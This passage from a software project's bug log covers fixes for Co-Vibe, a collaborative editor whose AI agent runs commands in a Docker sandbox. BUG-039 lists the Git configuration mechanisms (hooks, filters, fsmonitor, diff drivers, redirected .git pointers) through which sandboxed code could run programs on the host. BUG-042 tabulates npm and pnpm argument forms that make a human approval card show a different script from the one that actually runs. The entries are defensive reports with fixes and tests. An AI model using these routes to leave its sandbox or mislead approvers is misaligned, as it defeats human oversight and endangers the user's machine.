**Regression tests.** `tests/acceptance/local/roomClose.test.ts` failed before the fix in all three cases. `roomAuthorization.test.ts` covers the codes and an edit that waits for its membership check, with and without write access.

**Limits.** Newer Cloudflare compatibility dates may answer automatically. A second answer is ignored. Check the behavior on staging.

## BUG-039 — Code in the sandbox can run a program on the host through Git

**Status:** VERIFIED ON STAGING in [gate 7](staging/gate-7-report.md), 2026-12-26. On Windows only: Linux and macOS are not checked with Docker. Before: Fixed locally on 2026-12-23, staging pending. Not released, and not yet checked on Linux, macOS or staging. Found while the approval design of TASK-062 was prepared.

**Severity:** S0 (Critical). A cloned project or an AI-written file could leave the sandbox and act as the user who runs the runtime.

**Component:** every host Git call in `packages/git`, `packages/agent/src/changeset.ts` and `apps/runtime`, and the mounts in `DockerManager.ts`.

### Cause

Git starts programs that the settings of a repository name. The sandbox mounted the whole project, including `.git`, for writing, and the runtime later ran plain Git in the same folder. The Git calls had no protection: no fixed repository, no fixed settings, and the full environment of the user.

### Reproduction on commit `0455582`, with a program that only creates a file

- **Real Docker, agent copy:** the sandbox replaced the `.git` pointer. The `add -N` and `diff` that follow each AI edit ran the program on the host.
- **Real Docker, project:** the sandbox added a line to `.git/config`. `git status` on the host ran the program.
- **Without Docker, each one confirmed:** file system monitor, hooks, hooks in project files, filters (also required, included and with `=` in the name), external diff, diff driver, signing program, nested repository, loading of missing objects, merge program, and on Windows a `git.exe` in the project folder.
- **Without a program, also confirmed:** a pointer, link, shared folder or `core.worktree` made Git work on another folder of the host. A project without `.git` used the repository of a parent folder.

### Fix

1. `packages/git/src/hostGit.ts` is the only place that starts Git on the host. It uses the full path of Git, removes inherited `GIT_*` variables, and refuses a `.git` that leads elsewhere.
2. For an agent's copy, Git uses the metadata in the project. The `.git` in the copy is ignored.
3. Hooks, monitors, signing, background maintenance, submodule recursion and downloads are off. Filters, merge programs and configured hooks are found by name and overridden. Diffs use no external program.
4. The sandbox gets `.git` read-only. A link is refused, because Docker would mount what it leads to. A sandbox that started before the project had a `.git` is removed before Git runs.

### Changed behaviour

- A command in the Co-Vibe terminal can read Git data but can no longer commit or change settings. Commit in a terminal of the own computer, because the site has no button for it.
- Commits from Co-Vibe are not signed, and hooks such as `pre-commit` do not run for them.
- Files that need a filter, for example Git LFS, stay pointers in a clone and in an agent's copy. Co-Vibe refuses to commit or patch such a file instead of storing the wrong content.
- A change that needs a custom merge program is reported as a conflict.
- Git 2.31 or later is needed on the host.

### Remaining limits

- **Older sandboxes:** one that an earlier runtime version started can still write to `.git` until it is removed. Remove the `covibe-sandbox-…` containers when you update.
- **Your own tools:** Git in your own terminal or editor still follows the settings of the project. A project that was attacked before this fix can still contain such settings. Project files such as `package.json` scripts are not covered either.
- **Nested repositories:** their setting is overridden just before Git runs. A sandbox that changes `.gitmodules` at that exact moment could still win for `add` and `commit`. This was not reproduced.
- **Linux and macOS:** the tests ran on Windows only. CI runs the tests without Docker on Linux.

## BUG-040 — A runtime stops reconnecting after one failed attempt

**Status:** VERIFIED ON STAGING, 2026-12-26, with `13e1d90` on Windows. The runtime alone had no network for two minutes. The Worker reported it as offline all that time, and it answered again by itself 4.3 seconds after the network was back. The runtime of a removed member stopped for good, but without a reason, see BUG-055. The fix is `cafeed0`. Production release is not approved.

**Severity:** S1 (High). The runtime stayed offline until a person acted, after any outage that was longer than the first retry delay of one second.

**Component:** `WorkerClient` in `apps/runtime/src/server/workerClient.ts`.

**Root cause.** The client planned its next attempt only when the socket reported `close`, and ignored `error`. Node 22.13.0 does not report `close` for a connection that never opened:

| Attempt                                    | What Node 22.13.0 reports  |
| ------------------------------------------ | -------------------------- |
| Refused port, HTTP 401 or HTTP 503         | `error` only               |
| Dropped after the request was sent         | `error` only               |
| Dropped at once, or never answered         | Nothing, during 45 seconds |
| Open connection that is lost               | `close` 1006               |
| Open connection that gets an invalid frame | `error`, then `close` 1006 |

The client then stayed in `connecting` or `reconnecting` without a timer. The earlier unit tests used a fake socket that always reported `close`, so they did not show it.

**Fix.** [The connection rules](trd.md#runtime-connection-to-the-worker) are in the TRD.

- `error`, `close` or 10 seconds without an answer ends an attempt, whichever comes first. The socket is detached and closed before the next attempt is planned, so later events have no effect.
- A failed attempt does not say why. The client therefore asks the existing `/api/v1/runtime/pairing/validate` route, and stops if the pairing is refused with 401 or 403. Without this, the fix would have repeated a revoked pairing for up to 24 hours.
- Two faults in the same code were found and fixed: `connect()` during a later attempt opened a second connection, and a listener that disconnected the client on `connecting`, `reconnecting` or `connected` could leave a connection or timer behind.

**Regression tests.** `workerClientReconnect.test.ts` (29) and `tests/acceptance/local/runtimeReconnect.test.ts` (2). See [the results](testing.md#bug-040-verification--2026-12-23).

**Limits.** Only Node 22.13.0 on Windows was tested. The retry delays have no random part, so all runtimes try again at about the same time after a Worker outage. A connection that is lost without any event is still noticed only after three unanswered heartbeats, about one minute.

## BUG-041 — A stopped command leaves its child processes running

**Status:** VERIFIED ON STAGING in [gate 7](staging/gate-7-report.md), 2026-12-26. Before: Fixed locally, staging pending. The fix was verified in a real Docker container on Windows. It is not deployed.

**Severity:** S2 (Medium). After a time limit or a manual stop, the runtime said that a command had ended while processes that it had started, such as the test runner behind `npm test`, continued in the project's sandbox. They used its limited memory and process slots, and could still change project files. The sandbox limits held. Commands of the agent are not affected, because each one has its own sandbox, which is removed.

**Component:** `ProcessManager` in `apps/runtime/src/process/ProcessManager.ts`.

**Root cause.** Three faults in the script that stops a command:

- It searched `/proc` for `PPID`, but Linux writes `PPid`, so it never found a child.
- The other way, `pkill`, does not exist in the default image `node:22-bookworm-slim`. Where it exists, it reached the children only, not their children.
- The runtime did not wait for the script, so it reported the end before the signals were sent.

**Why no test showed it.** The live test looked for leftovers with `ps`, which the default image does not have either, and it used a command without children. An empty answer counted as a success.

**Fix.** The script stops each process before it lists its children, follows the whole tree through `/proc`, and then signals all of them. The runtime waits for it, for at most 5 seconds.

**Regression test.** `TEST-RUN-002` now starts a child and a grandchild, reads `/proc`, and first checks that this shows the processes that must be there. It failed 4 of 4 times with the old code and passed 4 of 4 times with the new one.

**Limits.** A process that detached from its parent before the stop is not found. It ends with the sandbox. The live test ran in an Alpine image, because the default image was not on the test computer.

## BUG-042 — The approval card can hide the script that a command really starts

**Status:** VERIFIED ON STAGING in [gate 7](staging/gate-7-report.md), 2026-12-26. Before: Fixed locally, staging pending. The approval system (TASK-062) was never deployed, so no released version had this defect.

**Severity:** S1 (High). A person could approve a command while the card named another script, or none. The sandbox limits held: no network, no secrets and only a disposable copy.

**Component:** `classifyCommand` in `packages/protocol/src/operations.ts`, `OperationGate` in the runtime, `AgentOperations` in the Worker, and the approval card.

**Reproduced with the real npm 10.9.2 and pnpm 12.4.2:**

| Command or setting                                 | Card showed      | What ran                     |
| -------------------------------------------------- | ---------------- | ---------------------------- |
| `npm run __proto__`                                | No script        | `__proto__`                  |
| `npm run -- -x build`                              | `build`          | `-x`                         |
| `npm run --if-present true build`                  | `true`           | `build`                      |
| `pnpm run /ev/`, with an empty script of that name | An empty script  | Every script that matches it |
| `scriptShell` in `pnpm-workspace.yaml`             | The right script | Another program in its place |

**Root cause.** The runtime predicted the script with its own reading of the arguments, which differed from that of npm and pnpm. Nothing compared the result with the command: validation dropped the key `__proto__` silently, and the Worker and the website did not notice that a script was missing.

**Two related gaps.** The runtime ran the command that came back with the approval, not its own. It also read a linked `package.json` through the link, which can lead to another file than in the sandbox. Neither could be used without a faulty Worker or a prepared link.

**Fix.**

- One function, `scriptOf`, names the script. It accepts only forms that npm and pnpm cannot read differently. All others are refused.
- `hidesScript` compares the command with the scripts that are shown. The runtime does not ask, the Worker answers 422 `SCRIPT_NOT_SHOWN` and saves nothing, and the card offers no approval.
- The runtime checks that validation changed none of the scripts, calculates the digest itself, and runs only its own proposal.
- Scripts run only in the main folder, from a normal `package.json`. pnpm is refused if `pnpm-workspace.yaml` has settings that are not known to be harmless.
- The policy version is now 2, so the Worker refuses a runtime with the older rules.

**Regression tests.** 12 tests of the gate failed before the fix. `shownScripts.test.ts` runs the real npm and pnpm and compares what they start with what the card shows.

**Limits.** The card shows the text of a script, not the files that the script runs. It still says that project scripts can run any code inside the container. The test with a linked `package.json` needs a right that this Windows account does not have, so it was skipped. `npm run --if-present <name>` is now refused, and `npm run <name> --if-present` works.

## BUG-043 — On Linux, a workspace terminal cannot change the files of the project

**Status:** VERIFIED ON LINUX IN CI, with real Docker. The fix is in the runtime of `f8caa8c`. On 2026-12-26 the owner accepted this evidence for the rights of files, instead of a check on a Linux computer. Found on 2026-12-24 by the first run of the Docker tests on Linux. `main` still has the defect.

**Severity:** S2 (Medium). No data or protection is lost, but terminals and commands that a person starts are of little use on Linux. Saving in the editor does not use the sandbox.

**Component:** `RESTRICTED` and `createContainer` in `apps/runtime/src/docker/DockerManager.ts`.

The sandbox always runs as user 10001. The project belongs to the account of the person, usually with files that only this account can write. Docker on Linux applies these rights, so the sandbox can read the project but not change it. The reverse also holds: files that the sandbox creates in a shared folder belong to user 10001, and the person may be unable to change or delete them. Docker Desktop on Windows hides both effects.

**Reproduced on Linux before the fix.** CI run 51536154123 at `a0923ca`, Ubuntu with real Docker: 7 tests failed, all with `Permission denied` or a command that could not write. They are the 4 new tests in `workspaceSandbox.test.ts` and the 3 in `untrustedGitSandbox.test.ts`. An earlier change had opened the rights of the files of those 3 tests. It was taken back, so they show the defect again.

**Not affected:** approved commands of the agent. They work on a copy in memory. macOS was not tested.

**Fix.** The owner chose to run the sandbox as the account that started the runtime. [ADR-019](architecture.md#adr-019--the-account-of-a-terminals-sandbox-on-linux) has the rules, the refused setups and the costs. The code is in `apps/runtime/src/docker/hostAccount.ts` and `ensureWorkspaceContainer`.

- Root, rootless Docker and user namespaces are refused, each with a message that says what to do.
- No right and no owner in the project is changed.
- The agent's sandbox did not change. `OperationGate` can no longer name the function that gives a terminal its sandbox.

**Verified on Linux after the fix.** CI run 51537176687 at `996cf43`, Ubuntu with real Docker: all 134 test files passed, with 1,500 tests passed, 0 failed and 1 skipped. The 7 tests above pass without any change of their expectations. They create, edit, rename and delete files, compare the owner and rights before and after, run a test that writes a report, and check that `.git` stays read-only. See [the results](testing.md#bug-043-on-linux--2026-12-24).

**Limits.**

- Rootless Docker and user namespaces were tested with a simulated description of Docker, not with such engines.
- The test computer was the Ubuntu runner of CI. Other distributions, SELinux and Docker Desktop on Linux were not tried.
- **Not verified:** a runtime on a real Linux computer that is connected to staging. CI runs the runtime's Docker code on Linux, but not against the deployed Worker.
- **Not verified:** the refusals on real engines with rootless Docker, user namespaces or Docker Desktop on Linux. These setups are not supported.
- Files that the old version created still belong to user 10001. The runtime does not change them. The person can correct their owner once, with their own tools.
- A sandbox of an earlier runtime process is never used again, but it may still run. Remove the `covibe-sandbox-…` containers when you update.

## BUG-044 — A stopped or timed-out command can be reported as if it ended by itself

**Status:** VERIFIED ON STAGING in [gate 7](staging/gate-7-report.md), 2026-12-26. Before: Fixed locally, staging pending. Not deployed. Found on 2026-12-24.

**Severity:** S2 (Medium). The command was stopped, but its result was wrong. For an approved command of the agent, the saved result and the audit log could say `failed` with exit code 137 instead of `stopped`. In a terminal, the message about the time limit could be missing. Approval and the limits of the sandbox were not affected.

**Component:** `spawnProcess` and `killProcessTree` in `apps/runtime/src/process/ProcessManager.ts`.

**Evidence.** CI run 51538581845 at `ccc70f2`: `TEST-RUN-002` failed, because a command that passed its time limit gave a result instead of `TIMEOUT`. 1,499 other tests passed. That commit changed only documents, and the same code had passed in the run before.

**Root cause.** The runtime sends the signal and waits until Docker confirms it. The signal also ends the output of the command. If that arrives first, the normal end of a command was reported. The fix of BUG-041 made this more likely, because it waits for the confirmation. `main` waits for less, but has the same order.

**Fix.** Once a stop has begun, the end of the output no longer decides the result. The complete wait for Docker, not only its last part, now ends after 5 seconds, so a Docker that never answers cannot keep the caller waiting.

**Regression tests.** 5 tests in `processManager.test.ts` give the two events in the harmful order. All 5 failed before the fix and passed 5 of 5 times after it. Docker is simulated there. `TEST-RUN-002` checks the same with real Docker, but meets the harmful order only by chance.

### Second part: a stop that nobody confirmed

**Problem.** The first fix (`bcd70b1`) still said that a command had stopped if Docker refused the request or gave no answer within 5 seconds. The terminal then showed `[Killed]` or `[Timeout]`, and the kill route answered `Process terminated`, although the command could still be running. The owner asked for this to be closed before staging.

**Rule now.** A stop counts as confirmed only if both are true:

- the script in the sandbox found the command, sent the signal, and saw that none of the processes it had listed is left;
- Docker says that the command is not running any more.

Everything else ends with `STOP_UNCONFIRMED` and the text "It may still be running": no answer, a refusal, a missing process number, or a process that survives the signal. The kill route then answers 504 instead of 200, and the terminal shows an error, not "Stopped".

**Commands of the agent.** Their result is saved only after Docker has removed the sandbox, and that also ends every process in it. So an unconfirmed stop becomes `stopped` after the removal, and `unknown` if the removal fails.

**Tests.** 9 cases with a simulated Docker, each for the time limit and for a stop by a person. All 9 failed on `bcd70b1`. One test with real Docker stops a normal command, one that ignores the signal, and one in a paused sandbox. The last two must be reported as unconfirmed, and the test then sees that they are still running. Three more tests cover the kill route and the gate of the agent.

**Limits.**

- A program that detaches itself completely before the stop, so that it is no child of the command any more, is not found in a person's terminal. It ends with the sandbox. For the agent, the sandbox is always removed.
- A command that ends by itself at the moment of the stop can be reported as unconfirmed. That is the safe direction.
- An unconfirmed command cannot be stopped again from the terminal. Restarting Docker or removing its sandbox ends it.
- If a person closes the tab of a running command, the runtime still tries to stop it, but nobody sees whether that was confirmed.

---

## BUG-045 — The hosted tests cannot reach the local runtime

**Status:** VERIFIED ON STAGING, 2026-12-25, with `d6a74e7`: all 11 hosted tests passed ([report](staging/gate-6j-report.md)). Not proven for production.

**Problem.** Two things would have made `hosted identities, real Worker room and local runtime pairing` fail in `tests/e2e/hosted-release.spec.ts`:

1. **Browser permission.** The test never allowed the staging site to contact this computer. Chromium 153 then blocks every request to `127.0.0.1:7891`. Seen on the published site in gate 5, and reproduced locally. Local tests did not show this, because their site is on this computer too.
2. **Sandbox image.** The test used `co-vibe-sandbox:latest`, because `staging:test` did not pass on an image. That image is not on the test computer and was never approved for staging. `staging.yml` built the same wrong image.

**Fix.** Only tests, the staging command and `staging.yml` changed.

- `allowLocalRuntime` gives one browser context the permission for the staging site in the manifest. It refuses every other address, also an empty one, which would mean all sites. No browser protection is turned off.
- `staging:test` uses `node:22-bookworm-slim` with the digest of [gate 0](staging/gate-0-report.md). Docker finds the image by this digest, so a moved tag cannot replace it. Another image in the settings is refused. The test also reads the digest back from the container that ran.
- `staging:test` stops before it creates an account if Docker, the image or the test browser is missing, or if port 7891 is in use.
- Hosted tests are skipped only if nobody asked for them. A partly set up run is an error. As before, a skipped test counts as a failure of the hosted run.

The digest is not in the staging manifest, because the published site records the checksum of the manifest.

**Tests.** `local-runtime-permission.spec.ts` uses a real Chromium, and a stand-in page instead of staging: before the permission the request is blocked, after it only the staging address gets through. Two other addresses and a second context stay blocked. Both tests failed before the fix. `scripts/staging.test.ts` covers the image, the digest, each missing prerequisite and the partly set up run. No assertion was removed or changed.

**Limits.** The browser tests do not run in CI. The corrected commit is published on staging ([step 6b](staging/gate-6b-report.md)), but whether the hosted test now passes is known only after gate 6.

**Acceptance.** All 9 hosted tests pass on staging.

---

## BUG-046 — A computer with a slightly slow clock cannot pair

**Status:** VERIFIED ON STAGING, 2026-12-25, with `d6a74e7`: all 11 hosted tests passed ([report](staging/gate-6j-report.md)). Not proven for production.

**Problem.** After the Worker accepts a pairing code, it sends a grant with the time of issue. The runtime checked `iat <= now` with **its own clock**. If that clock was behind, the grant seemed to come from the future. The runtime refused it, although the Worker answered 200 and the code was used up. The person read only "Pairing declined, invalid or expired". With a difference of about one second it depended on the moment. With a larger one, pairing never worked.

It failed closed: nobody got access through it.

**Evidence.** In [gate 6](staging/gate-6-report.md) four hosted tests failed at this step, on a computer that was 0.8 to 1.6 seconds behind. The answer of the staging Worker was not recorded, so the link to that run is very likely, not proven. Locally, the real code of the Worker and of the runtime, each with its own clock, could not pair at 1, 2 and 30 seconds.

**Fix.** Only the check of the time of issue, and only where a runtime reads the answer to its own pairing request (`RuntimeGrantResponseSchema`), allows a clock that is up to **30 seconds** behind.

- **Why 30 and not the proposed 60.** The measured difference was at most 1.6 seconds. Windows sets the clock from the hardware clock after sleep, in whole seconds. Between two synchronizations a clock drifts: 50 parts per million, more than usual, are 30 seconds in a week. 5 or 10 seconds would fail after some days offline. More than 30 points to a clock that needs repair, and the person should know.
- **Unchanged.** The Worker still allows no difference (`RuntimeGrantSchema`). The expiry and the longest lifetime have no tolerance anywhere. The signature, the runtime, the workspace, the single use of a challenge and the live check of the membership stay as they were. A slow computer may keep a grant up to 30 seconds longer in its own list, but the Worker refuses it on time. That was so before.
- **Reasons.** The runtime writes why a pairing failed to its terminal, for example `Pairing failed (clock_behind_90s)` with one sentence of help. A reason is a fixed word with a number at most. The answer to the browser did not change.
- **Hosted tests.** They report the same word as `HOSTED_PAIRING_FAILED`, which `staging:test` keeps. All other error text is still deleted.

**Tests.** `apps/api/tests/runtimePairing.test.ts` uses the real Worker and runtime code with two clocks: 1 hour ahead to 30 seconds behind pairs, 31 seconds to 1 hour behind is refused with the reason, a used challenge stays used, and the Worker refuses a grant that is 1 second early, wrongly signed or expired. `apps/runtime/tests/runtimePairing.test.ts` has 14 bad grants and all other reasons, and checks that no code, token or identity is written. `independentRuntimes` reads a reason from a real runtime process.

**Environment, a separate matter.** The test computer has the usual Windows settings (`time.windows.com`, about every 9 hours) and was synchronized on the same day, 6 hours before the tests. An earlier version of the gate 6 report said "never", which was wrong: the status that was read is lost when the time service restarts. The event log shows 13 changes "synchronized with the hardware clock" in three days, all to exactly half a second, as after a sleep. This explains a difference of about a second on a healthy computer. It was not tested whether a new synchronization lasts until the next sleep. No setting was changed.

**Limits.** The Worker compares the time of a new grant with its own clock without tolerance. If two Cloudflare machines differ, a check right after the pairing could fail. This was not seen.

**Acceptance.** All 9 hosted tests pass on staging, with a runtime and a Worker from the same new commit.

## BUG-047 — A hosted test expects the former answer to a repeated approval

**Status:** VERIFIED ON STAGING, 2026-12-25, with `d6a74e7`: all 11 hosted tests passed ([report](staging/gate-6j-report.md)). Not proven for production.

**Problem.** `hosted identities, real Worker room and local runtime pairing` approves a change as person A and again as person B, and expects 404 for the second approval. The runtime answers 200. The line is from before `0455582`, which decided that a repeated approval gets the known result and is never applied twice ([ADR-017](architecture.md)). `apps/runtime/tests/pairing.test.ts` already expects 200. The hosted test had never got this far before.

**Is it a security problem?** No sign of it. With the code of `000f2e7`, a repeated approval never changed the file again, also not after somebody edited it or put it back. Two approvals at the same time applied the change once. A rejection afterwards got 409, and a person without access 403. The [report](staging/gate-6e-report.md#why-one-test-failed) has the table.

**Fix.** The review steps moved into `tests/acceptance/scenarios/reviewDecisions.ts`. The hosted test calls them with Gemini, and `tests/acceptance/local/reviewDecisions.test.ts` calls the same code with a scripted model. All former checks stay, except the outdated line. New are:

- Both people approve again, with the file as approved, after a later edit, and after it was put back. Each time the answer must be 200 with `accepted`, and the file must stay as it is.
- A rejection after the approval gets 409, and an approval after a rejection gets 404.
- A failed check names the decision and the answer. Before, the report could only say "Expected: 404, Received: 200".

`apps/runtime/tests/pairing.test.ts` has the same cases for a whole file without Git.

**Do the tests find the fault?** With a fault put in on purpose, where a repeated approval answers 200 but writes the file again, both tests fail. The fault was removed again.

**Steps that staging has not reached yet.** The step with an outdated proposal passes in the local rehearsal. The steps of `hosted membership downgrade revokes an existing issued runtime grant` gave the expected answers in a throwaway copy against the local Worker. Neither is evidence for staging.

**The false alarm.** The helper outside the repository no longer stops for 404 or 409 alone. It still stops for 401 and 403, and now also if a file changed without a valid approval.

**Also outdated.** The table of the endpoints in [testing.md](testing.md) named `409 STALE` for a second approval. It now names the decided answer.

**Acceptance.** The corrected test passes on staging, together with the other 8.

## BUG-048 — An unfinished AI answer is reported as a completed task

**Status:** VERIFIED ON STAGING in [gate 7](staging/gate-7-report.md), 2026-12-26. Only the step limit occurred there. The other endings are covered by simulated answers. Before: FIXED LOCALLY — STAGING PENDING, 2026-12-25, commit `52ec2a7`.

**Severity:** S2. Nobody's work is lost, but the person is told that a task succeeded when it did not.

**Component:** `packages/agent/src/model/gemini.ts`, `orchestrator.ts`, `repair.ts`, and the new `answer.ts`.

**Problem.** Gemini also answers with HTTP 200 when it blocks a request, gives no answer, stops for safety reasons, or writes an invalid tool call. The agent treated all of these as an empty, finished answer and reported "Task executed successfully". Two more cases looked like success: a task that reached its limit of 5 steps showed the raw output of the last tool as its answer, and an answer that was cut off at the length limit did not say so.

**Fix.**

- A blocked, missing, broken-off or invalid answer fails the task with its reason. None of the tools in such an answer runs.
- An empty answer without any earlier tool fails too. Silence after a tool is still accepted.
- At the step limit or the length limit, the answer and the progress message say that the task may be unfinished.
- Changes that were proposed before stay available for review. Approval rules did not change.

**Regression.** `packages/agent/tests/unfinishedAnswer.test.ts` has 8 tests with answers written after that documentation. 7 of them failed before the fix.

**Limits.** No real blocked or invalid answer was seen, and no AI request was made for this fix.

**Hosted check, prepared and not run.** `hosted-unfinished-answers.spec.ts` uses the real Worker and runtime with 6 scripted answers, without a request to Google. It checks the end of the run, the file, and the status in the database. The same steps pass locally in `tests/acceptance/local/unfinishedAnswers.test.ts`, and failed with the agent from before the fix.

**Acceptance.** On staging, no run ends as completed without an answer or a tool, and a run at its step limit says so. This is row 12 of [gate 7](staging/gate-7-to-10-plan.md#gate-7-two-people-two-computers).

## BUG-049 — Two people can end up in different workspaces of one project

**Status:** VERIFIED ON STAGING in [gate 7](staging/gate-7-report.md), 2026-12-26. Two accounts on one computer opened a new project 19 ms apart. Before: FIXED LOCALLY — STAGING PENDING, 2026-12-25. The hosted test with two browsers [passed](staging/gate-6j-report.md) with `d6a74e7`. Two real people are still due.

**Severity:** S1. Nothing is deleted, but people do not see each other, and work seems to be gone.

**Component:** `apps/api/src/services/firstWorkspace.ts`, `apps/api/src/services/projectService.ts`, `apps/web/src/features/projects/ProjectsPage.tsx`.

**Problem.** The website opens the first workspace of the list, and creates one if the list is empty. If two people opened a new project at the same moment, each created a workspace and worked alone in it. The Worker also listed workspaces without an order, so two people could open different ones later.

**First fix, `0f7677b`.** The Worker lists the oldest workspace first, and the website reads the list again after creating one. This left a gap:

- Two first visits still saved two workspaces.
- If one save was slower than the other person's save and second read together, they worked apart. What was written in the younger workspace could not be reached afterwards.
- The dashboard sorted times as text. With the same millisecond or a whole second, it could name another workspace than the project's list.

**Complete fix, [`d6a74e7`](https://github.com/Jinansh28/Co-Vibe/commit/d6a74e74f6f206aa6eb2b02fbf5de314edbbdfb1), without a migration.** [ADR-020](architecture.md) has the reasons.

1. The first workspace of a project has an ID that is calculated from the project's ID. `workspaces.id` is the primary key, so the database itself accepts only one. Another ID is used only after a saved workspace was seen.
2. The website asks for a workspace only if there is none (`onlyIfNone`). A request that arrives late gets the saved workspace, with 200 instead of 201.
3. All three lists use one order: the first workspace, then by time, then by ID.

**Existing data.** Nothing is changed, moved or deleted. A project that has a workspace gets no other one, and opens the oldest as before.

**Regression.**

| Test                                            | Shows                                                                                                                                                              |
| ----------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| `pnpm db:rehearse`, on real PostgreSQL          | A second visit waits for the first and is then refused. If the first was not saved, the second creates the workspace. Of 8 visits at the same moment, one is saved |
| `tests/acceptance/local/firstWorkspace.test.ts` | Real local Worker and room, simulated database: at the same moment, with a slow save, and with a late request, both people share one document                      |
| `tests/acceptance/local/workspaceOrder.test.ts` | 12 visits at once, older projects, equal and whole-second times, viewers, failures and a lost answer                                                               |
| `hosted-first-workspace.spec.ts`, test 10 of 11 | Two browsers open one workspace. Passed on staging with `d6a74e7`                                                                                                  |

The three room tests fail with the former service, because two workspaces are saved.

**Limits.**

- While a new Worker version is being published, the former version can still answer some requests. Two first visits in these seconds can still save two workspaces. The new version then opens the same one for everybody.
- A page that was loaded before the update does not send `onlyIfNone`. It can add an empty second workspace, but opens the first one.
- If a project already had two workspaces with work in them, everybody opens the older one. No page lets people choose the other.

**Acceptance.** On staging, two people open a new project at the same moment, one workspace is saved, and both see each other. `hosted-first-workspace.spec.ts` checks this with two browsers on one computer. With two real people it is row 17 of [gate 7](staging/gate-7-to-10-plan.md#gate-7-two-people-two-computers).

---

## BUG-050 — An editor does not see files that only other people have

**Status:** VERIFIED ON STAGING in [gate 7](staging/gate-7-report.md), 2026-12-26. Before: FIXED LOCALLY — STAGING PENDING, 2026-12-25. Staging does not have the fix.

**Severity:** S2. Nothing is lost, but the second person sees "Could not load files" or only their own files, so two people cannot start working together.

**Component:** `apps/web/src/features/editor/FileTree.tsx`, `apps/web/src/components/layout/AppLayout.tsx`.

**Problem.** Everybody has their own copy of the project on their own computer. The Explorer and the file search of an owner or editor listed only that copy. The room already had the names of the shared files, but the website showed them only to viewers. The hosted tests did not find it: they open the file for both people through each person's own runtime.

**Fix.** Below their own files, owners and editors see "Shared, not on this computer". The file search lists these files too. They open from the room, also without a runtime. The buttons to create and delete are not offered there, because the file does not exist on this computer. Saving writes it to the person's own copy, as before. Nothing changed in the Worker, the room, the runtime or the permissions.

**Regression.** `FileTree.test.tsx` (the list, without a runtime, and unchanged for viewers), `AppLayout.room.test.tsx` (the page passes the list on, also to the search), and `reload.test.ts` (the shared text opens and can be edited without a runtime). The first two fail without the fix. The third passed before too: only the way to open the file was missing.

**Limits.**

- A file appears after somebody has opened it in the editor. The complete project is not copied to other computers. Git is the way to share it.
- The room keeps the text of a file that was deleted on a computer, so its name can still appear in this list.

**Acceptance.** On staging, B, without the file and without a runtime, opens a file that A has open. Both see each other's edits. Row 18 of [gate 7](staging/gate-7-to-10-plan.md#gate-7-two-people-two-computers).

---

## BUG-051 — The site does not say why files, access or agent commands are missing

**Status:** VERIFIED ON STAGING, 2026-12-26, with `13e1d90`: both reasons in the Explorer, the notice after a removal, and the reason for a refused command of the agent.

**Severity:** S2. Nothing is lost and nothing is allowed that should not be. But a person cannot continue without help: it stopped the owner at the start of gate 7.

**Component:** `apps/web/src/features/editor/useFiles.ts`, `FileTree.tsx`, `apps/web/src/components/layout/AppLayout.tsx`, `apps/runtime/src/server/pairingServer.ts`.

**Problem.** Seen on staging with `b2d1eaf`:

1. The Explorer said only "Could not load files". It said the same without a connected runtime and when the browser refused the connection from the site to the computer.
2. A person who was removed from a project saw "Connection failed" and "No files currently shared".
3. Commands of the agent need a Git repository with a commit. A new project has none. The runtime refused the commands, but only the AI model was told. The person saw no question and no reason, and the run ended at its step limit.

**Fix.** The Explorer names the reason and the next step. A notice says that the access has ended. The run shows why a command was refused. The rules did not change: the server still decides about access, and commands still need a separate Git copy and an approval.

**Regression.** `useFiles.test.ts` (both reasons), `AppLayout.room.test.tsx` (the notice after a removal, and none for a viewer), and `pairing.test.ts` (the reason in the progress, with and without Git).

**Limits.** A browser reports a stopped runtime and a refused connection in the same way, so one message covers both. Co-Vibe does not create the Git repository itself.

## BUG-052 — The site shows a connected runtime after its pairing has ended

**Status:** VERIFIED ON STAGING, 2026-12-29, with `2ca7be2`: after a lost and returned role, the page did not claim a connected runtime, and a new pairing worked. The runtime also said why it was disconnected.

**Fix:** when the Worker ends a connection for good, the runtime also ends the access of the browsers that were paired with it (`revokePairing` in `tokenManager.ts`). The site then asks for a new pairing. Another pairing on the same computer is not touched. Test: `pairing.test.ts`.

**Severity:** S3. Access ends as it should. Only the display is wrong.

**Seen on staging:** B lost the editor role while B's runtime was connected, and got it back shortly after. The top bar still said "Runtime Connected", and the terminal worked. But the Worker answered every Git request with `RUNTIME_OFFLINE`, for several minutes, until B paired again. The site gave no hint. In a second try with a shorter loss of the role, Git kept working, but the site said "Runtime Disconnected".

**Cause:** a lost role ends the connection to the Worker for good, on purpose. The site reads only the local pairing, not that connection. The exact order was not investigated.

**Until then:** open the runtime connection and pair again.

## BUG-053 — A cancelled command is saved as failed

**Status:** FIXED LOCALLY — STAGING PENDING, 2026-12-27.

**Fix:** a command that ends with an error after the cancellation is saved as `stopped`. A command that had already succeeded keeps its result. Test: `operationGate.test.ts`.

**Severity:** S3. The sandbox was removed after 2.6 seconds, the task is saved as `cancelled`, and no project file changed.

**Seen on staging:** a person cancelled the task while an approved command ran. The command was saved as `failed` with exit code 137. The [design](architecture.md) says `stopped`.

**Cause:** removing the sandbox ends the command, and its exit code arrives before the cancellation is looked at (`inSandbox` in `apps/runtime/src/server/operationGate.ts`). A local test with that order gives the same result.

**What it does not affect.** Checked on 2026-12-26 with local tests. Docker, the Worker's database and the time of the cancellation were simulated in them:

- **Cancellation.** The end is reported only after the sandbox was removed. If it cannot be removed, the command is saved as `unknown`, and never as ended. A cancelled command is never saved as successful.
- **Audit.** The database writes one row for each step in the same transaction, for `failed` as for `stopped`, and a saved end cannot be changed (`pnpm db:rehearse`, with a real PostgreSQL). Nothing is missing. **The word is wrong, though:** somebody who reads only the row of the command sees a failure. The run itself records the cancellation and its time.
- **Replay.** `failed` is final, like `stopped`. The command cannot start again, neither with its old start nor with a new one. A repeated approval only shows the saved end, and the cancelled run accepts no new command.

**Tests:** `apps/runtime/tests/operationGate.test.ts` and `tests/acceptance/local/operations.test.ts`, both with BUG-053 in the name.

## BUG-054 — A person who is alone in a room is reconnected about every 33 seconds

**Status:** VERIFIED ON STAGING, 2026-12-26, with `f8caa8c`. One person worked alone for 101 seconds: no disconnection, and all 24 lines were there after a reload.

**Severity:** S2. It affected everybody who works alone, all the time, also while they typed.

**Component:** `apps/api/src/durable-objects/WorkspaceRoom.ts`.

**Seen on staging with `13e1d90`.** After the other person had left, the connection of the remaining person was lost and opened again after 19, 52 and 85 seconds. With two people in the room, both connections stayed open for 12 minutes.

